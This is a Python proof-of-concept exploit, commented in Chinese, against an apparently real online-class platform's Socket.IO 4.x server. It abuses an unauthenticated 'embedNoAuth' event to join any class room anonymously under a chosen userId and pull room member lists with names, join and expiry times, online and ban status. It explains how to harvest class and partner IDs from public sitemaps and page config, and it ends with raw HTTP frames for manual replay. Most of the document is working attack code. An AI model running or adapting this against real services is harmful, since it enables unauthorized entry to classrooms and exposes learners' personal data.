#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Socket.IO 4.x (engine.io v4, EIO=4) 匿名入房 PoC
漏洞：embedNoAuth 事件不做任何身份/授权校验 —— 任意匿名者用任意 userId 即可加入
      "<partnerId>:<classId>" 房间，服务端回 authed{success:true} 并主动推送
      roomMembersUpdate（房间成员 userId / 显示名 / 加入时间 / 过期时间 / 在线 / 封禁）。

用法:
  python3 eio_embed_noauth.py https://<HOST> <CLASS_ID> <PARTNER_ID> [USER_ID] [ORIGIN]

参数来源:
  <CLASS_ID>   公开 sitemap：https://<WWW>/sitemaps/classes.xml、/sitemaps/sessions.xml；
               或从任一课堂页 URL 取（形如 /discovery/<classId>）
  <PARTNER_ID> 课堂页 HTML 内 __RUNTIME_CONFIG__.defaultPartnerId
  [USER_ID]    任意字符串（攻击者自选，服务端不校验其归属）
  [ORIGIN]     默认取 base 的 scheme+host；若服务端校验 Origin，改成目标主站 Origin

成功判据（poll GET 返回的帧）:
  42["authed",{"success":true,...}]
  42["roomMembersUpdate",{"members":[{"room":"<partnerId>:<classId>","userId":"...",
      "name":"...","firstJoined":<ms>,"expiresAt":<s>,"connected":true,"banned":false}]}]

坑（都是实测踩过的）:
  - engine.io v4 心跳：服务端 GET 下发 "2"，客户端必须 POST "3"；不回则在
    pingTimeout（常见 20s）后被断开，后续请求报 "Session ID unknown"。
  - POST 的 Content-Type 必须 text/plain;charset=UTF-8，body 是原始帧文本，不能 JSON 包装。
  - 一帧可能有多个报文，分隔符是 \x1e (RS)，必须拆分后再判断。
  - 命名空间必须先发 "40" 建连，再发 "42[...]" 业务事件。
"""
import json
import sys
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
RS = "\x1e"


def frames(body):
    return [f for f in body.split(RS) if f]


def main():
    if len(sys.argv) < 4:
        print(__doc__)
        return 1

    base = sys.argv[1].rstrip("/")
    class_id = sys.argv[2]
    partner_id = sys.argv[3]
    user_id = sys.argv[4] if len(sys.argv) > 4 else "probe-%d" % int(time.time())
    origin = sys.argv[5] if len(sys.argv) > 5 else base

    s = requests.Session()
    s.trust_env = False  # 不走系统代理；需要代理时显式设置 proxies
    s.headers.update({"User-Agent": UA, "Origin": origin, "Referer": origin + "/"})
    url = base + "/socket.io/"

    # ---- 1) engine.io v4 轮询握手（匿名即可，无需任何凭据）----
    r = s.get(url, params={"EIO": 4, "transport": "polling",
                           "t": int(time.time() * 1000)}, timeout=15)
    r.raise_for_status()
    hs = frames(r.text)[0]
    if not hs.startswith("0"):
        print("[!] 握手异常: %r" % r.text[:200])
        return 1
    meta = json.loads(hs[1:])
    sid = meta["sid"]
    print("[+] handshake sid=%s upgrades=%s pingInterval=%s pingTimeout=%s"
          % (sid, meta.get("upgrades"), meta.get("pingInterval"), meta.get("pingTimeout")))

    q = {"EIO": 4, "transport": "polling", "sid": sid}

    def post(payload):
        return s.post(url, params=q, data=payload, timeout=15,
                      headers={"Content-Type": "text/plain;charset=UTF-8"})

    # ---- 2) 连接默认命名空间 "/" ----
    post("40")
    ns_ok = False
    for f in frames(s.get(url, params=q, timeout=15).text):
        print("[ns] %s" % f[:160])
        ns_ok = f.startswith("40")
    if not ns_ok:
        print("[!] 命名空间连接失败")
        return 1

    # ---- 3) embedNoAuth：无票入房，userId 任意 ----
    payload = json.dumps(["embedNoAuth", {
        "userId": user_id,
        "room": class_id,
        "classId": class_id,
        "isEmbeddedLobby": True,
        "partnerId": partner_id,
    }], separators=(",", ":"))
    post("42" + payload)

    # ---- 4) 拉 authed + roomMembersUpdate，顺带保活 ----
    got_auth = got_members = False
    deadline = time.time() + 30
    while time.time() < deadline:
        body = s.get(url, params=q, timeout=30).text
        for f in frames(body):
            if f == "2":          # ping -> pong
                post("3")
                continue
            if f == "1":          # server close
                print("[!] 服务端断开会话")
                return 1
            print("[<] %s" % f[:600])
            if f.startswith('42["authed"') and '"success":true' in f.replace(" ", ""):
                got_auth = True
            if f.startswith('42["roomMembersUpdate"'):
                got_members = True
        if got_auth and got_members:
            break

    ok = got_auth and got_members
    print("[%s] authed=%s roomMembersUpdate=%s" % ("OK" if ok else "FAIL", got_auth, got_members))
    return 0 if ok else 2


if __name__ == "__main__":
    sys.exit(main())

# ============================================================================
# 原始 HTTP 帧（照此手工重放亦可）
# ----------------------------------------------------------------------------
# 1) GET https://<HOST>/socket.io/?EIO=4&transport=polling
#    Origin: <主站>
#    -> 200 body: 0{"sid":"<SID>","upgrades":["websocket"],"pingInterval":25000,
#                   "pingTimeout":20000,"maxPayload":1000000}
#
# 2) POST https://<HOST>/socket.io/?EIO=4&transport=polling&sid=<SID>
#    Content-Type: text/plain;charset=UTF-8
#    body: 40
#    -> 200 "ok"；随后 GET -> 40{"sid":"<SID2>"}
#
# 3) POST 同 URL&sid=<SID>   body:
#    42["embedNoAuth",{"userId":"<任意>","room":"<CLASS_ID>","classId":"<CLASS_ID>",
#                       "isEmbeddedLobby":true,"partnerId":"<PARTNER_ID>"}]
#    -> 200 "ok"
#
# 4) GET 同 URL&sid=<SID>
#    -> 42["authed",{"success":true,"isExternalUserAssignedName":false}]\x1e
#       42["roomMembersUpdate",{"members":[{"room":"<PARTNER_ID>:<CLASS_ID>",
#          "userId":"<任意>","name":"Learner 2312234","firstJoined":1794001558623,
#          "expiresAt":1796075158,"connected":true,"banned":false}]}]
#
# 5) 保活：GET 侧出现 "2" -> POST body "3"，否则 pingTimeout 后断连
#    （断连后继续用旧 sid 会得到 "Session ID unknown"）
# ============================================================================